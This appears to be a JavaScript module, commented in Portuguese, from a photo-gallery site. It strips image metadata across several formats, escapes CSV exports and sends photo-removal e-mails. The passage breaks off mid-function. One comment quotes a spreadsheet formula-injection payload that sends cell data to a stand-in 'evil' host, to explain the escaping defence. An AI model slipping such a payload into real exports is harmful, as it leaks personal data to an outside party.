const JPEG_STRIP_MARKERS = new Set([
  0xE1, 0xE2, 0xE3, 0xE4, 0xE5, 0xE6, 0xE7, 0xE8,
  0xE9, 0xEA, 0xEB, 0xEC, 0xED, 0xEE, 0xEF, 0xFE,
]);

/**
 * @param {Uint8Array} bytes
 */
function stripJpeg(bytes) {
  // SOI, depois segmentos `FF xx <len16> <payload>`; após cada SOS vêm os dados
  // comprimidos, até o próximo marcador de verdade. O progressivo tem vários
  // SOS. A cópia PARA no EOI: Motion Photo (MP4) e segunda imagem vêm colados
  // depois dele, com GPS próprio.
  if (bytes[0] !== 0xFF || bytes[1] !== 0xD8) return null;
  const out = [bytes.subarray(0, 2)];
  let i = 2;
  while (i + 1 < bytes.length) {
    if (bytes[i] !== 0xFF) return null; // fora de sincronia: não arrisque, devolva o original
    const marker = bytes[i + 1];
    if (marker === 0xFF) { i++; continue; } // byte de preenchimento
    if (marker === 0xD9) { out.push(bytes.subarray(i, i + 2)); break; }
    if (marker === 0xD8 || marker === 0x01 || (marker >= 0xD0 && marker <= 0xD7)) { i += 2; continue; }
    if (i + 3 >= bytes.length) return null;
    const len = (bytes[i + 2] << 8) | bytes[i + 3];
    if (len < 2 || i + 2 + len > bytes.length) return null; // comprimento corrompido
    let fim = i + 2 + len;
    if (marker === 0xDA) {
      // Dentro dos dados, `FF 00` é um 0xFF literal e `FF D0..D7` é reinício.
      for (; fim < bytes.length; fim++) {
        if (bytes[fim] !== 0xFF || fim + 1 >= bytes.length) continue;
        const prox = bytes[fim + 1];
        if (prox !== 0x00 && prox !== 0xFF && !(prox >= 0xD0 && prox <= 0xD7)) break;
      }
    }
    if (!JPEG_STRIP_MARKERS.has(marker)) out.push(bytes.subarray(i, fim));
    i = fim;
  }
  return concatBytes(out);
}

// Chunks PNG ancilares que guardam metadado ou texto arbitrário. As críticas
// (IHDR/PLTE/IDAT/IEND) e as de cor (gAMA/cHRM/sRGB/iCCP) ficam — sem elas a
// imagem muda de aparência ou nem abre.
const PNG_STRIP_CHUNKS = new Set(['eXIf', 'tEXt', 'iTXt', 'zTXt', 'tIME', 'dSIG']);

/**
 * @param {Uint8Array} bytes
 */
function stripPng(bytes) {
  const SIG = [0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A];
  for (let i = 0; i < SIG.length; i++) if (bytes[i] !== SIG[i]) return null;
  const out = [bytes.subarray(0, 8)];
  const view = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  let i = 8;
  while (i + 8 <= bytes.length) {
    const len = view.getUint32(i);
    const type = String.fromCharCode(bytes[i + 4], bytes[i + 5], bytes[i + 6], bytes[i + 7]);
    const total = 12 + len; // len + type(4) + data + crc(4)
    if (len > bytes.length || i + total > bytes.length) return null;
    if (!PNG_STRIP_CHUNKS.has(type)) out.push(bytes.subarray(i, i + total));
    i += total;
    if (type === 'IEND') break;
  }
  return concatBytes(out);
}

// WebP é RIFF: header de 12 bytes e uma sequência de chunks alinhados a 2.
// EXIF e XMP são chunks próprios, então some com eles e reescreva o tamanho
// declarado no header — que é o passo fácil de esquecer e que deixaria o
// arquivo inválido.
const WEBP_STRIP_CHUNKS = new Set(['EXIF', 'XMP ']);

/**
 * @param {Uint8Array} bytes
 */
function stripWebp(bytes) {
  /** @param {number} o */
  const tag = o => String.fromCharCode(bytes[o], bytes[o + 1], bytes[o + 2], bytes[o + 3]);
  if (tag(0) !== 'RIFF' || tag(8) !== 'WEBP') return null;
  const view = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  const body = [];
  let i = 12;
  while (i + 8 <= bytes.length) {
    const type = tag(i);
    const len = view.getUint32(i + 4, true); // RIFF é little-endian
    const padded = len + (len % 2); // chunk ímpar leva 1 byte de padding
    if (i + 8 + padded > bytes.length) return null;
    if (!WEBP_STRIP_CHUNKS.has(type)) body.push(bytes.subarray(i, i + 8 + padded));
    i += 8 + padded;
  }
  const bodyBytes = concatBytes(body);
  const header = new Uint8Array(12);
  header.set(bytes.subarray(0, 12));
  new DataView(header.buffer).setUint32(4, bodyBytes.length + 4, true); // 'WEBP' + corpo
  return concatBytes([header, bodyBytes]);
}

// HEIC/AVIF são ISO-BMFF, e aqui o metadado não é um segmento no começo do
// arquivo: é um *item* declarado em `meta/iinf`, cujos bytes moram lá dentro do
// `mdat` e são endereçados por deslocamento absoluto na tabela `meta/iloc`.
//
// Por isso não dá para podar como nos outros formatos: **remover** os bytes do
// EXIF empurraria tudo o que vem depois e invalidaria todos os deslocamentos do
// `iloc` — inclusive os da própria imagem, que abriria corrompida. A limpeza é
// ZERAR NO LUGAR: o arquivo mantém exatamente o mesmo tamanho, todo
// deslocamento continua válido, e os bytes do EXIF deixam de existir.
//
// O parser aborta (devolve null → o chamador recusa o anexo) a qualquer coisa
// que ele não entenda por completo. É deliberado: "não sei ler este arquivo" e
// "este arquivo está limpo" não podem virar a mesma resposta.
const HEIF_META_ITEM_TYPES = new Set([
  'Exif', // EXIF: GPS, modelo/serial do aparelho, data e hora
  'mime', // XMP e afins (o content_type fica no `infe`; item de metadado do mesmo jeito)
]);

// O item de EXIF continua declarado no `iinf` depois da limpeza (a tabela é que
// não pode ser reescrita sem mover bytes), então deixar só zeros no lugar dele
// faz um leitor que pede o EXIF *explicitamente* receber lixo: o Pillow, por
// exemplo, levanta "not a TIFF file". Em vez de um buraco, deixamos um EXIF
// VÁLIDO E VAZIO — cabeçalho TIFF com zero entradas — e o resto zerado.
export const EXIF_VAZIO = [
  0x00, 0x00, 0x00, 0x00, // exif_tiff_header_offset: o TIFF começa logo em seguida
  0x4D, 0x4D, 0x00, 0x2A, // 'MM\0*' — TIFF big-endian
  0x00, 0x00, 0x00, 0x08, // IFD0 fica no byte 8
  0x00, 0x00,             // zero entradas
  0x00, 0x00, 0x00, 0x00, // sem próximo IFD
];

// Assinaturas textuais de metadado. A varredura final procura por elas no
// resultado JÁ limpo: se sobrou alguma, é porque havia uma cópia que a tabela
// não declarava, e aí o certo é recusar em vez de anexar. Todas têm 6+ bytes,
// então casar por acaso dentro de dado comprimido é desprezível.
const METADATA_SIGNATURES = [
  'Exif\x00\x00',
  'http://ns.adobe.com/xap/',
  '<x:xmpmeta',
  '<?xpacket',
];

/**
 * Lista as caixas ISO-BMFF em [start, end). Null a qualquer inconsistência —
 * parser que "conserta" um tamanho errado é parser que corrompe arquivo.
 * @param {Uint8Array} bytes
 * @param {DataView} view
 * @param {number} start
 * @param {number} end
 * @returns {{type: string, dataStart: number, end: number}[]|null}
 */
function isoBoxes(bytes, view, start, end) {
  const out = [];
  let i = start;
  while (i + 8 <= end) {
    let size = view.getUint32(i);
    let head = 8;
    const type = String.fromCharCode(bytes[i + 4], bytes[i + 5], bytes[i + 6], bytes[i + 7]);
    if (size === 1) {
      // `largesize` de 64 bits. Acima de 4 GB não é anexo de 2 MB — recuse.
      if (i + 16 > end || view.getUint32(i + 8) !== 0) return null;
      size = view.getUint32(i + 12);
      head = 16;
    } else if (size === 0) {
      size = end - i; // "até o fim do arquivo", só válido na última caixa
    }
    if (size < head || i + size > end) return null;
    out.push({ type, dataStart: i + head, end: i + size });
    i += size;
  }
  return i === end ? out : null; // sobra de bytes soltos: não entendemos o arquivo
}

/**
 * Lê um inteiro de 0, 4 ou 8 bytes, como o `iloc` codifica. Devolve null no
 * que não couber em número seguro — o chamador aborta.
 * @param {DataView} view
 * @param {number} off
 * @param {number} size
 */
function isoUint(view, off, size) {
  if (size === 0) return 0;
  if (size === 4) return view.getUint32(off);
  if (size === 8) return view.getUint32(off) === 0 ? view.getUint32(off + 4) : null;
  return null;
}

/**
 * @param {Uint8Array} bytes
 */
function stripHeif(bytes) {
  const view = new DataView(bytes.buffer, bytes.byteOffset, bytes.byteLength);
  const top = isoBoxes(bytes, view, 0, bytes.length);
  if (!top) return null;
  // `moov` é sequência de imagem/vídeo: outra árvore de metadado (`udta`,
  // `meta` por track) que este parser não percorre. Não finja tê-la limpado.
  if (top.some(b => b.type === 'moov')) return null;

  const meta = top.find(b => b.type === 'meta');
  const faixas = meta && faixasDeMetadado(bytes, view, meta, bytes.length);
  if (!faixas) return null;
  const { redact, iinf } = faixas;

  // Caixa `uuid` no topo é o outro lugar onde XMP/EXIF costuma aparecer, fora
  // da tabela de itens. Zerar o conteúdo mantém a caixa (e o tamanho) válida.
  for (const b of top) if (b.type === 'uuid') redact.push([b.dataStart + 16, b.end, 'uuid']);

  const out = new Uint8Array(bytes);
  for (const [from, to, tipo] of redact) {
    out.fill(0, from, to);
    if (tipo === 'Exif' && to - from >= EXIF_VAZIO.length) out.set(EXIF_VAZIO, from);
  }

  // Varredura final: se uma assinatura de metadado sobreviveu, havia cópia que
  // as tabelas não declaravam. Recusar é a resposta certa — o portão do
  // chamador existe justamente para o caso de não termos certeza.
  //
  // Fora da varredura fica o `iinf`, e só ele: ali moram os NOMES dos itens, e
  // um item de EXIF se chama literalmente "Exif". O `\0` que termina o nome
  // seguido do primeiro byte do tamanho da próxima caixa forma "Exif\0\0" sem
  // haver EXIF algum — e a limpeza inteira era recusada por causa disso. Só um
  // arquivo escrito por um codificador de verdade mostrou isso; a fixture
  // sintética batia com o parser porque fomos nós que escrevemos as duas.
  const varrer = [[0, iinf.dataStart], [iinf.end, out.length]];
  for (const sig of METADATA_SIGNATURES) {
    for (const [from, to] of varrer) if (indexOfAscii(out.subarray(from, to), sig) >= 0) return null;
  }
  return out;
}

/**
 * Onde moram os itens de metadado (EXIF e XMP) de um HEIF, pelas tabelas da caixa
 * `meta`. Null a qualquer coisa que não dê para ler por completo.
 * @param {Uint8Array} bytes o arquivo, ou só o começo dele, até o fim da `meta`
 * @param {DataView} view
 * @param {{ dataStart: number, end: number }} meta
 * @param {number} total o tamanho do arquivo (Infinity quando só se tem o começo)
 * @returns {{ redact: [number, number, string][], iinf: { dataStart: number, end: number } } | null}
 */
function faixasDeMetadado(bytes, view, meta, total) {
  const metaChildren = isoBoxes(bytes, view, meta.dataStart + 4, meta.end); // FullBox: 4 bytes de version+flags
  if (!metaChildren) return null;

  const iinf = metaChildren.find(b => b.type === 'iinf');
  const iloc = metaChildren.find(b => b.type === 'iloc');
  const idat = metaChildren.find(b => b.type === 'idat');
  if (!iinf || !iloc) return null;

  /** @type {[number, number, string][]} Faixas [início, fim, tipo do item) a zerar */
  const redact = [];

  // --- iinf: quais itens são metadado ---------------------------------------
  /** @type {Map<number, string>} */
  const metaItems = new Map();
  {
    const v = bytes[iinf.dataStart];
    let p = iinf.dataStart + 4;
    if (v === 0) { p += 2; } else { p += 4; } // entry_count: 16 bits na v0, 32 nas demais
    const entries = isoBoxes(bytes, view, p, iinf.end);
    if (!entries) return null;
    for (const e of entries) {
      if (e.type !== 'infe') return null;
      const ver = bytes[e.dataStart];
      // v0/v1 sequer têm campo `item_type` — sem ele não dá para saber o que o
      // item carrega, e um item de EXIF sem nome passaria batido.
      if (ver < 2) return null;
      const idSize = ver === 2 ? 2 : 4;
      const at = e.dataStart + 4;
      if (at + idSize + 2 + 4 > e.end) return null;
      const id = idSize === 2 ? view.getUint16(at) : view.getUint32(at);
      const t = String.fromCharCode(...bytes.subarray(at + idSize + 2, at + idSize + 6));
      if (HEIF_META_ITEM_TYPES.has(t)) metaItems.set(id, t);
    }
  }

  // --- iloc: onde os bytes de cada item moram -------------------------------
  {
    const p0 = iloc.dataStart;
    const ver = bytes[p0];
    if (ver > 2) return null;
    let p = p0 + 4;
    if (p + 2 > iloc.end) return null;
    const offsetSize = bytes[p] >> 4;
    const lengthSize = bytes[p] & 0x0F;
    const baseOffsetSize = bytes[p + 1] >> 4;
    const indexSize = ver === 1 || ver === 2 ? (bytes[p + 1] & 0x0F) : 0;
    p += 2;
    let count;
    if (ver < 2) { count = view.getUint16(p); p += 2; } else { count = view.getUint32(p); p += 4; }
    for (let n = 0; n < count; n++) {
      const idSize = ver < 2 ? 2 : 4;
      if (p + idSize + 2 > iloc.end) return null;
      const id = idSize === 2 ? view.getUint16(p) : view.getUint32(p);
      p += idSize;
      let construction = 0;
      if (ver === 1 || ver === 2) { construction = view.getUint16(p) & 0x0F; p += 2; }
      const dataRef = view.getUint16(p);
      p += 2;
      const baseOffset = isoUint(view, p, baseOffsetSize);
      if (baseOffset === null) return null;
      p += baseOffsetSize;
      if (p + 2 > iloc.end) return null;
      const extents = view.getUint16(p);
      p += 2;
      for (let e = 0; e < extents; e++) {
        p += indexSize;
        const off = isoUint(view, p, offsetSize);
        p += offsetSize;
        const len = isoUint(view, p, lengthSize);
        p += lengthSize;
        if (p > iloc.end || off === null || len === null) return null;
        const itemType = metaItems.get(id);
        if (!itemType) continue;
        // Item de metadado cujos bytes não estão neste arquivo (`dataRef`) ou
        // que é montado a partir de outro item (`construction 2`): não temos o
        // que zerar e não sabemos afirmar que saiu limpo.
        if (dataRef !== 0 || construction > 1) return null;
        const base = construction === 1 ? (idat ? idat.dataStart : null) : 0;
        if (base === null) return null;
        const from = base + baseOffset + off;
        const to = from + len;
        if (from < 0 || to > total || to < from) return null;
        redact.push([from, to, itemType]);
      }
    }
  }
  return { redact, iinf };
}

/**
 * Os mesmos itens, lendo só o COMEÇO do arquivo (o download passa em fluxo).
 * @param {Uint8Array} bytes o que já chegou
 * @returns {[number, number, string][] | 'falta' | 'nao'} 'falta': a `meta` ainda não chegou inteira
 */
export function metadadoNoComecoDoHeif(bytes) {
  const n = bytes.length, view = new DataView(bytes.buffer, bytes.byteOffset, n);
  let i = 0;
  while (i + 16 <= n) {
    const type = String.fromCharCode(bytes[i + 4], bytes[i + 5], bytes[i + 6], bytes[i + 7]);
    if (i === 0 && type !== 'ftyp') return 'nao';
    const curto = view.getUint32(i), head = curto === 1 ? 16 : 8;
    const size = curto === 1 ? view.getUint32(i + 8) * 2 ** 32 + view.getUint32(i + 12) : curto;
    if (size < head) return 'nao';
    if (type === 'meta') return i + size > n ? 'falta' : faixasDeMetadado(bytes, view, { dataStart: i + head, end: i + size }, Infinity)?.redact || 'nao';
    i += size;
  }
  return 'falta';
}

/**
 * Procura uma assinatura ASCII no meio dos bytes. Null-safe e sem alocar o
 * arquivo inteiro como string.
 * @param {Uint8Array} bytes
 * @param {string} needle
 */
function indexOfAscii(bytes, needle) {
  const first = needle.charCodeAt(0);
  outer: for (let i = 0; i + needle.length <= bytes.length; i++) {
    if (bytes[i] !== first) continue;
    for (let j = 1; j < needle.length; j++) if (bytes[i + j] !== needle.charCodeAt(j)) continue outer;
    return i;
  }
  return -1;
}

// GIF é uma sequência de blocos: extensões (`0x21`) e imagens (`0x2C`) até o
// terminador `0x3B`. Metadado — inclusive XMP, que viaja como Application
// Extension — fica nas extensões de comentário (0xFE), aplicação (0xFF) e texto
// (0x01); a de controle gráfico (0xF9) fica, porque ela é quem carrega o tempo
// de cada quadro e a cor transparente.
//
// Preço explícito: a extensão de aplicação NETSCAPE2.0 é o que faz um GIF
// animado repetir, e ela sai junto — o anexo toca uma vez em vez de em loop.
// Uma lista de "aplicações inofensivas" seria a mesma armadilha de duas listas
// que este arquivo já pagou uma vez.
const GIF_STRIP_EXTENSIONS = new Set([0x01, 0xFE, 0xFF]);

/**
 * @param {Uint8Array} bytes
 */
function stripGif(bytes) {
  const sig = String.fromCharCode(...bytes.subarray(0, 6));
  if (sig !== 'GIF87a' && sig !== 'GIF89a') return null;
  let i = 13; // assinatura (6) + descritor de tela lógica (7)
  if (bytes[10] & 0x80) i += 3 * (1 << ((bytes[10] & 0x07) + 1)); // tabela global de cores
  if (i > bytes.length) return null;

  /** Fim da cadeia de sub-blocos que começa em `at`, ou null. @param {number} at */
  const endOfSubBlocks = at => {
    let p = at;
    while (p < bytes.length) {
      const len = bytes[p];
      if (len === 0) return p + 1; // bloco terminador
      p += 1 + len;
    }
    return null;
  };

  const out = [bytes.subarray(0, i)];
  while (i < bytes.length) {
    const introducer = bytes[i];
    if (introducer === 0x3B) { out.push(bytes.subarray(i, i + 1)); return concatBytes(out); }
    if (introducer === 0x21) {
      const label = bytes[i + 1];
      const end = endOfSubBlocks(i + 2);
      if (end === null) return null;
      if (!GIF_STRIP_EXTENSIONS.has(label)) out.push(bytes.subarray(i, end));
      i = end;
      continue;
    }
    if (introducer === 0x2C) {
      let p = i + 10; // separador + posição/tamanho (8) + byte de flags
      if (p > bytes.length) return null;
      if (bytes[i + 9] & 0x80) p += 3 * (1 << ((bytes[i + 9] & 0x07) + 1)); // tabela local de cores
      const end = endOfSubBlocks(p + 1); // + o byte de "LZW minimum code size"
      if (end === null) return null;
      out.push(bytes.subarray(i, end));
      i = end;
      continue;
    }
    return null; // bloco desconhecido: fora de sincronia, não arrisque
  }
  return null; // acabou sem terminador
}

/**
 * @param {Uint8Array[]} chunks
 */
function concatBytes(chunks) {
  const total = chunks.reduce((n, c) => n + c.length, 0);
  const out = new Uint8Array(total);
  let at = 0;
  for (const c of chunks) { out.set(c, at); at += c.length; }
  return out;
}

/**
 * @param {string} b64
 */
export function bytesFromBase64(b64) {
  const bin = atob(b64);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}

/**
 * @param {Uint8Array} bytes
 */
export function base64FromBytes(bytes) {
  // Em blocos: String.fromCharCode(...bytes) com 2 MB estoura o limite de
  // argumentos da engine.
  let bin = '';
  const CHUNK = 0x8000;
  for (let i = 0; i < bytes.length; i += CHUNK) {
    bin += String.fromCharCode(...bytes.subarray(i, i + CHUNK));
  }
  return btoa(bin);
}

// Devolve { base64, stripped, format }. Qualquer imprevisto devolve o original
// com stripped=false, e o chamador recusa o anexo: foto não segue sem limpeza.
/**
 * @param {string} b64
 */
export function stripImageMetadata(b64) {
  let bytes;
  try { bytes = bytesFromBase64(b64); } catch { return { base64: b64, stripped: false, format: 'unknown' }; }
  if (bytes.length < 12) return { base64: b64, stripped: false, format: 'unknown' };

  let format = 'unknown';
  /** @type {Uint8Array|null} */
  let cleaned = null;
  try {
    if (bytes[0] === 0xFF && bytes[1] === 0xD8) { format = 'jpeg'; cleaned = stripJpeg(bytes); }
    else if (bytes[0] === 0x89 && bytes[1] === 0x50) { format = 'png'; cleaned = stripPng(bytes); }
    else if (String.fromCharCode(bytes[0], bytes[1], bytes[2], bytes[3]) === 'RIFF') { format = 'webp'; cleaned = stripWebp(bytes); }
    else if (String.fromCharCode(bytes[4], bytes[5], bytes[6], bytes[7]) === 'ftyp') {
      const marca = String.fromCharCode(...bytes.slice(8, 12)).toLowerCase();
      format = marca.startsWith('avif') ? 'avif' : 'heic';
      cleaned = stripHeif(bytes);
    }
    else if (String.fromCharCode(bytes[0], bytes[1], bytes[2]) === 'GIF') { format = 'gif'; cleaned = stripGif(bytes); }
  } catch {
    cleaned = null;
  }

  if (!cleaned || cleaned.length === 0 || cleaned.length > bytes.length) {
    return { base64: b64, stripped: false, format };
  }
  try {
    return { base64: base64FromBytes(cleaned), stripped: true, format };
  } catch {
    return { base64: b64, stripped: false, format };
  }
}

// Sniff magic bytes from the start of a base64 payload to confirm it's an image
// (not an arbitrary blob smuggled through the removal-upload field).
/**
 * @param {string} b64
 */
export function isLikelyImage(b64) {
  let head;
  try { head = atob(b64.slice(0, 32)); } catch { return false; }
  /** @param {number} i */
  const byte = i => head.charCodeAt(i);
  if (byte(0) === 0xFF && byte(1) === 0xD8 && byte(2) === 0xFF) return true;                         // JPEG
  if (byte(0) === 0x89 && byte(1) === 0x50 && byte(2) === 0x4E && byte(3) === 0x47) return true;     // PNG
  if (head.slice(0, 4) === 'GIF8') return true;                                                      // GIF
  if (head.slice(0, 4) === 'RIFF' && head.slice(8, 12) === 'WEBP') return true;                      // WebP
  if (head.slice(4, 8) === 'ftyp' && /heic|heif|heix|hevc|mif1|avif/.test(head.slice(8, 20))) return true; // HEIC/AVIF
  return false;
}

// CSV export helpers (shared by the consent / removal / metrics exports).
//
// INJEÇÃO DE FÓRMULA — o motivo de este arquivo não ser trivial. Campos como
// `consenter_name`, `user_agent`, `referrer` vêm crus do visitante. Excel/
// Sheets tratam uma célula começando com `=`,`+`,`-`,`@`,TAB,CR como fórmula e
// executam ao abrir — ex.: `=HYPERLINK("https://evil/?x="&A1,"clique")`. Aspas
// de CSV não bloqueiam isso (são citação, não escape de fórmula); a execução
// roda no computador do admin, com os dados pessoais abertos na tela.
//
// Defesa: prefixar com apóstrofo, que a planilha lê como "isto é texto".
const CSV_FORMULA_PREFIX = /^[-=+@\t\r]/;

/**
 * @param {unknown} v
 */
export function csvCell(v) {
  if (v === null || v === undefined) return '';
  let s = String(v);
  // Caracteres de controle fora, antes de tudo — não são dado legítimo e dão
  // para forjar a estrutura do arquivo.
  // eslint-disable-next-line no-control-regex
  s = s.replace(/[\x00-\x08\x0b\x0c\x0e-\x1f\x7f]/g, '');
  if (CSV_FORMULA_PREFIX.test(s)) s = "'" + s;
  return /[",\n\r]/.test(s) ? '"' + s.replace(/"/g, '""') + '"' : s;
}

/**
 * @param {string} filename
 * @param {string[]} cols
 * @param {Record<string, any>[]} rows
 */
export function csvResponse(filename, cols, rows) {
  const head = cols.map(csvCell).join(',');
  const lines = rows.map(r => cols.map(c => csvCell(r[c])).join(','));
  // Leading BOM so Excel opens UTF-8 (accents) correctly.
  const csv = '﻿' + [head, ...lines].join('\r\n') + '\r\n';
  return new Response(csv, {
    headers: {
      ...dataSecurityHeaders('text/csv; charset=utf-8'),
      // Nome vem de chamador interno, mas é interpolado num cabeçalho HTTP:
      // aspas e CR/LF fora, sempre, para que a origem do valor nunca precise
      // ser reauditada quando alguém acrescentar um export novo.
      'Content-Disposition': `attachment; filename="${String(filename).replace(/[^\w.-]/g, '_')}"`,
    },
  });
}

// Corpo de toda chamada ao Resend. Numa PRÉVIA de PR (`AMBIENTE = "previa"`,
// só no bloco [previews] do wrangler.toml — ver src/previa.js) o assunto ganha
// "[PRÉVIA] " na frente: o e-mail sai de verdade, para dar para testar o
// fluxo inteiro, mas ninguém o confunde com um do site real. Em produção a
// variável não existe e o corpo sai idêntico ao JSON.stringify de antes.
//
// Com a ferramenta "E-mail → tudo para o dono" da prévia (`PREVIA_EMAIL =
// "dono"`, que só src/previa.js põe no env), todo e-mail vai para ADMIN_EMAIL
// e o assunto diz para quem ele iria: dá para testar a confirmação de um
// pedido ou o código por e-mail com qualquer endereço inventado sem escrever
// para ninguém de fora.
/**
 * @param {{ AMBIENTE?: string, PREVIA_EMAIL?: string, ADMIN_EMAIL?: string } | null | undefined} env
 * @param {Record<string, unknown>} dados
 */
export function corpoResend(env, dados) {
  if (!env || !ehPrevia(env)) return JSON.stringify(dados);
  /** @type {Record<string, unknown>} */
  const corpo = { ...dados };
  let marca = '[PRÉVIA] ';
  if (env.PREVIA_EMAIL === 'dono' && env.ADMIN_EMAIL) {
    const para = /** @type {unknown[]} */ ([]).concat(dados.to ?? []).map(String).join(', ');
    corpo.to = env.ADMIN_EMAIL;
    delete corpo.cc;
    delete corpo.bcc;
    if (para.toLowerCase() !== env.ADMIN_EMAIL.toLowerCase()) marca = `[PRÉVIA → ${para}] `;
  }
  if (typeof dados.subject === 'string' && !dados.subject.startsWith('[PRÉVIA')) corpo.subject = marca + dados.subject;
  return JSON.stringify(corpo);
}
/**
 * O teto de e-mails do site inteiro por dia: UMA janela fixa (vira à meia-noite
 * UTC) para todo envio — ver EMAIL_TETO_DIA. Sem vaga, o e-mail não sai e o
 * caso fica no registro de degradações (o pedido de remoção continua no
 * painel).
 * @param {Env} env
 * @param {'comum' | 'alerta'} [classe] `alerta`: aviso ao dono de que algo está
 *   errado; tem EMAIL_RESERVA_ALERTAS vagas que o resto do site não gasta
 */
export async function cotaDeEmail(env, classe = 'comum') {
  if (!env.RATELIMIT) return true;
  if (classe !== 'alerta' && !await checkRateLimit(env, 'global', 'email-dia-comum', EMAIL_TETO_DIA - EMAIL_RESERVA_ALERTAS, 86400)) {
    noteDegraded('e-mail do dia esgotado', `o teto de ${EMAIL_TETO_DIA - EMAIL_RESERVA_ALERTAS} e-mails por dia foi atingido (volta à meia-noite UTC); o resto fica no painel`);
    return false;
  }
  if (!await checkRateLimit(env, 'global', 'email-dia', EMAIL_TETO_DIA, 86400)) {
    noteDegraded('e-mail do dia esgotado', `o teto de ${EMAIL_TETO_DIA} e-mails por dia foi atingido (volta à meia-noite UTC)`);
    return false;
  }
  return true;
}

/**
 * Ainda há vaga para um e-mail comum hoje? Só olha, não gasta: para a tela
 * avisar ANTES de dizer "código enviado".
 * @param {Env} env
 */
export async function haCotaDeEmail(env) {
  return !env.RATELIMIT || peekRateLimit(env, 'global', 'email-dia-comum', EMAIL_TETO_DIA - EMAIL_RESERVA_ALERTAS, 86400);
}

/**
 * @param {Env} env
 * @param {Pedido} req
 */
export async function sendRemovalEmail(env, req) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey) return false;
  if (!(await cotaDeEmail(env))) return false;

  const methodLabel = /** @type {Record<string, string>} */ ({ number: 'Número da foto', url: 'Link da foto', upload: 'Arquivo enviado', galeria: 'Pedido pela galeria' })[req.method] || req.method;
  const esc = escape; // canonical 5-char escaper — never reintroduce the 3-char variant
  const galeria = req.origem === 'galeria';
  const motivo = /** @type {Record<string, string>} */ ({ eu: 'Sou eu na foto', menor: 'Sou responsável por um menor na foto', outro: 'Outro motivo' })[req.motivo] || '';
  // Linhas só do pedido em que a foto é conhecida (feito na galeria, ou com o
  // link dela): qual é, e o que o site fez com ela. O link abre a galeria; o dono logado vê a foto marcada.
  const linhasGaleria = galeria ? `
    ${req.capitulo ? `<tr><td style="padding:8px 0;color:#666">Capítulo</td><td style="padding:8px 0">${esc(req.capitulo)}</td></tr>` : ''}
    ${req.fotoNome ? `<tr><td style="padding:8px 0;color:#666">Foto</td><td style="padding:8px 0">${esc(req.fotoNome)}</td></tr>` : ''}
    <tr><td style="padding:8px 0;color:#666">Situação</td><td style="padding:8px 0">${req.ocultada ? 'A foto já estava <strong>oculta</strong> da galeria. Decida no painel → Pedidos' : 'A foto <strong>continua na galeria</strong> até você decidir. Painel → Pedidos: “Remover da galeria” ou “Manter na galeria”'}</td></tr>` : '';

  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">🗑 Solicitação de remoção de foto</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">Recebida via fotos.lucafchala.com</p>
  <table style="width:100%;border-collapse:collapse;font-size:14px">
    <tr><td style="padding:8px 0;color:#666;width:120px">Projeto</td><td style="padding:8px 0"><strong>${esc(req.eventTitle)}</strong> &nbsp;<span style="color:#aaa">/${esc(req.eventSlug)}</span></td></tr>
    <tr><td style="padding:8px 0;color:#666">Tipo</td><td style="padding:8px 0">${esc(methodLabel)}</td></tr>
    ${req.prioridade ? '<tr><td style="padding:8px 0;color:#b00020;font-weight:bold" colspan="2">PRIORIDADE: o pedido é de responsável por um menor de idade</td></tr>' : ''}
    ${motivo ? `<tr><td style="padding:8px 0;color:#666">Motivo</td><td style="padding:8px 0">${esc(motivo)}</td></tr>` : ''}
    ${linhasGaleria}
    ${req.value ? `<tr><td style="padding:8px 0;color:#666">${req.method === 'galeria' ? 'Galeria' : 'Identificação'}</td><td style="padding:8px 0">${esc(req.value)}</td></tr>` : ''}
    ${req.method === 'upload' ? `<tr><td style="padding:8px 0;color:#666">Arquivo</td><td style="padding:8px 0">${esc(req.fileName || 'em anexo')}</td></tr>` : ''}
    ${req.email ? `<tr><td style="padding:8px 0;color:#666">E-mail</td><td style="padding:8px 0">${esc(req.email)}</td></tr>` : ''}
    ${req.phone ? `<tr><td style="padding:8px 0;color:#666">Telefone</td><td style="padding:8px 0">${esc(req.phone)}</td></tr>` : ''}
    ${req.message ? `<tr><td style="padding:8px 0;color:#666;vertical-align:top">Mensagem</td><td style="padding:8px 0">${esc(req.message)}</td></tr>` : ''}
    ${req.isca ? '<tr><td style="padding:8px 0;color:#666;vertical-align:top">Atenção</td><td style="padding:8px 0">O campo escondido do formulário veio preenchido: pode ser robô, ou o preenchimento automático de quem pediu. O pedido está no painel como os outros</td></tr>' : ''}
    <tr><td style="padding:8px 0;color:#666">Data</td><td style="padding:8px 0;color:#888;font-size:12px">${dataHoraBR(req.createdAt)}</td></tr>
  </table>
  <p style="margin-top:24px;font-size:12px;color:#bbb">Gerencie as solicitações em fotos.lucafchala.com/dashboard</p>
</div>`;

  /** @type {{ from: string, to: (string|undefined)[], subject: string, html: string, attachments?: {filename: string, content: string}[] }} */
  const body = {
    from: 'Fotos <noreply@lucafchala.com>',
    to: [env.ADMIN_EMAIL],
    subject: `${req.prioridade ? '🚨 PRIORIDADE (menor) · ' : ''}🗑 Remoção solicitada — ${req.eventTitle}`,
    html,
  };

  if (req.fileBase64 && req.fileName) {
    // O nome vem cru do formulário público e vira o filename do anexo MIME.
    // sanitizeFilename() tira travessia de caminho, CR/LF e dupla extensão —
    // ver o comentário em security.js para o que cada uma delas faria aqui.
    body.attachments = [{ filename: sanitizeFilename(req.fileName), content: req.fileBase64 }];
  }

  const res = await fetch('https://api.resend.com/emails', {
    method: 'POST',
    signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
    headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
    body: corpoResend(env, body),
  });
  if (!res.ok) {
    const text = await res.text().catch(() => res.status);
    throw new Error(`Resend ${res.status}: ${text}`);
  }
  return true;
}

/**
 * @param {Env} env
 * @param {Pedido} req
 */
export async function sendResolvedEmail(env, req) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !req.email) return false;
  if (!(await cotaDeEmail(env))) return false;

  const esc = escape; // canonical 5-char escaper — never reintroduce the 3-char variant

  const html = `
